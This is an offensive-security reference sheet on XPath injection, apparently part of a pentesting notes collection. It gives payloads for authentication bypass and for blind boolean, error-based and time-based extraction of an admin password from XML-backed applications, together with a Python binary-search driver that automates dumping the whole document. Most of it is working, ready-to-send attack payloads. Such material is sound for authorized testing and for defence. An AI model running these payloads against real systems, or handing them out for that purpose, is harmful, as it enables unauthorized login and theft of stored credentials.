# Injection & Boolean-Blind Extraction

The breakout basics, then the full inferential methodology — the direct analogue of
`../sqli` blind extraction, adapted to XPath's quirks (no `<`/`>` on strings, no
comment-to-EOL). This is where you turn a single true/false signal into the whole XML
document. Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

---

## 1. Breakout fundamentals (re-balance, never truncate)

XPath 1.0 has **no comment syntax**, so you cannot comment out the tail of the
expression the way SQL does with `-- -`. Every payload must leave the *whole*
expression syntactically valid. The idiom: close your literal, inject logic, and append
a tautology that absorbs whatever the app concatenates after you.

```
app template:   //user[name='‹INJ›' and password='‹P›']
you send:       ' or '1'='1
result:         //user[name='' or '1'='1' and password='‹P›']   ← valid, widened
```

⚑ **Operator precedence:** `and` binds tighter than `or`. The above parses as
`name='' or ('1'='1' and password='‹P›')` — the right side is still false unless the
password matches, but the left `name=''` plus the leading `or` make the predicate true
overall only if you dominate with OR. For a guaranteed auth bypass, make your `or` wrap
the *entire* tail (see `06` §auth). The reliable universal form:

```
‹INJ› = ' or '1'='1' or 'a'='a
→ //user[name='' or '1'='1' or 'a'='a' and password='‹P›']
```

**Quote-balance rule:** count the quotes. Your payload plus the template's trailing quote
must be even. `' or '1'='1` adds three quotes + the template's closing quote = four. If
it errors, add/remove a trailing `or 'a'='` fragment until balanced.

---

## 2. Building the boolean oracle

You need two inputs that are logically TRUE and FALSE and produce *distinguishable*
responses. Candidate signals, in order of reliability:

1. **Login success vs failure** (XML-auth targets) — the cleanest oracle.
2. **Result count** — "1 result" vs "0 results", or list length.
3. **Presence of a known marker string** in the response body.
4. **HTTP status / error** — 200 vs 500 (use the conditional-error oracle, `§6`).
5. **Response length / timing** — last resort (`§7`).

```
TRUE  :  ' and '1'='1
FALSE :  ' and '1'='2
```
Send both, diff the responses, and lock in the discriminator (a string, a length band, a
status). Everything downstream is: *does `‹cond›` make the page look like TRUE or FALSE?*

---

## 3. Find the target and its length first

Before char-walking, confirm the node exists and get its length so you know the loop
bound (and can detect the end).

```
' and count(//user)>0 and '1'='1                              (something to read)
' and boolean(//user[name='admin']) and '1'='1                (the row you want)
' and string-length(//user[name='admin']/password)=‹LEN› and '1'='1
```
Binary-search the length instead of linear-scanning:
```
' and string-length(//user[name='admin']/password)>16 and '1'='1
' and string-length(//user[name='admin']/password)>8  and '1'='1   ... narrow to LEN
```

---

## 4. Char-by-char extraction — three strategies

### Strategy 1 — equality scan (simplest, ≤95 req/char)
Walk each position, try each candidate char:
```
' and substring(//user[name='admin']/password,‹n›,1)='‹c›' and '1'='1
```
Reduce the alphabet first with a class test (`§5`) so you try ~16, not 95, chars.

### Strategy 2 — `starts-with` prefix growth (robust)
Grow a confirmed prefix; avoids off-by-one on `substring` indexing and whitespace.
```
' and starts-with(//user[name='admin']/password,'‹known›‹c›') and '1'='1
```

### Strategy 3 — binary search (fastest: 7–8 req/char)
XPath 1.0 can't do `substring(...)>'m'` (string `>` coerces to number → NaN). Two ways to
get ordering:

**(a) XPath 2.0+ — `string-to-codepoints` + integer compare ★** (clean):
```
' and string-to-codepoints(//user[name='admin']/password)[‹n›]>‹mid› and '1'='1
```
7 requests per char over the printable ASCII range (32–126).

**(b) XPath 1.0 — `substring-before` index walk ★** (the classic workaround): map the
unknown char to its position in a known ordered alphabet, binary-search the index.
```
' and string-length(substring-before('‹ALPHA›',substring(//user[name='admin']/password,‹n›,1)))>‹mid› and '1'='1
```
- `‹ALPHA›` = your ordered charset, e.g.
  `abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%^&*()-_=+`.
- A char in `ALPHA` at index *i* ⇒ `substring-before` returns the first *i* chars ⇒
  `string-length`=*i*. Binary-search *i*, then map back to the char.
- ⚑ If the char isn't in `ALPHA`, `substring-before`='' ⇒ length 0 (ambiguous with
  index 0). Put a sentinel at index 0 (`ALPHA` starting with a char that never appears)
  so length 0 = "not in set" and real chars start at 1.

### Driver pseudocode
```python
alpha = "abcdefghijklmnopqrstuvwxyz0123456789"            # ordered, index-0 sentinel optional
length = binsearch(lambda n: oracle(f"string-length({TARGET})>{n}"))
out = ""
for pos in range(1, length+1):
    lo, hi = 0, len(alpha)-1
    while lo < hi:
        mid = (lo+hi)//2
        cond = (f"string-length(substring-before('{alpha}',"
                f"substring({TARGET},{pos},1)))>{mid}")
        if oracle(cond): lo = mid+1
        else:            hi = mid
    out += alpha[lo]
    print(out)
# oracle(cond) sends  ' and {cond} and '1'='1  and returns True iff response looks TRUE
```

---

## 5. Shrink the alphabet before scanning (saves most requests)

One request can classify a char's family; do this first, then scan only that family.

```
' and translate(substring(‹T›,‹n›,1),'0123456789','')='' and '1'='1      (char is a digit)
' and translate(substring(‹T›,‹n›,1),'abcdefghijklmnopqrstuvwxyz','')='' and '1'='1  (lowercase)
' and matches(substring(‹T›,‹n›,1),'[A-Z]') and '1'='1                   (uppercase; 2.0+)
' and matches(substring(‹T›,‹n›,1),'[0-9a-f]') and '1'='1                (hex; 2.0+)
```
`translate(x,SET,'')=''` is TRUE when every char of `x` is in `SET` — a pure-XPath-1.0
class test. `matches()` (regex) is cleaner but needs 2.0+.

---

## 6. Conditional-error oracle (when the only signal is 200 vs 500)

Some apps show identical pages for true/false but 500 on an XPath runtime error. Turn the
bit into "error vs no error":

```
' and substring(‹T›,‹n›,1)='‹c›' and string-length(name(/*[0 div 0]))>0 and '1'='1
```
- When the char matches, the right clause is evaluated and `[0 div 0]` raises → 500.
- When it doesn't, short-circuit avoids the error → 200.
- ⚑ Short-circuit behaviour varies by engine; if it always errors, move the error term so
  it's only reached on the TRUE branch, or invert (error on FALSE).

Portable error triggers: `0 div 0`, a bad predicate index, `substring(x,1,-1)` (some
engines), or a type cast that fails on 2.0+.

---

## 7. Time-blind (no boolean, no error, no reflection)

Last resort — gate a slow operation on the condition. XPath has no `sleep()`.

**2.0+ — dead `doc()` ★** (only the TRUE branch hangs on connect timeout):
```
' and (if(substring(‹T›,‹n›,1)='‹c›') then doc('http://10.255.255.1/') else 1) and '1'='1
```
Use a non-routable/blackhole IP so FALSE returns instantly and TRUE stalls for the
network timeout. Calibrate against a known-true and known-false baseline (3+ samples;
network jitter is noisy — more than for SQLi `SLEEP`).

**2.0+ — heavy computation** (when egress is blocked):
```
' and (if(‹cond›) then count((1 to 6000000)[. mod 2=0]) else 1) and '1'='1
```

**XPath 1.0 — no native delay.** 1.0 has no `if`, no large-range generator, and no
`doc()`. Timing-blind is effectively a 2.0+/XQuery technique; on a confirmed 1.0 engine
with no boolean or error signal, pivot to OOB only if the engine somehow exposes a
network function (rare) — otherwise the injection may be genuinely blind-dead and you
rely on `count()`/response-length micro-differences.

---

## 8. From one value to the whole tree

Repeat extraction across the document, driven by structure discovery (`03` §D):

1. `count(//user)` → how many records.
2. For each `i` in `1..count`: extract `name(//user[i]/*[1..childCount])` to learn the
   field names, then extract each field's value.
3. Fold multiple fields per record into one loop with `concat()` (`03` §F4):
   ```
   ' and starts-with(concat(//user[‹i›]/name,':',//user[‹i›]/password),'‹known›') and '1'='1
   ```
4. Automate — hand the oracle to `xcat` (`08`), which does exactly this walk (and prefers
   OOB/`doc()` when available for speed).

> Extract only what proves impact (one credential pair, one secret) on client targets.
> The full-dump capability is the finding; you don't need to exfiltrate every record to
> demonstrate it.
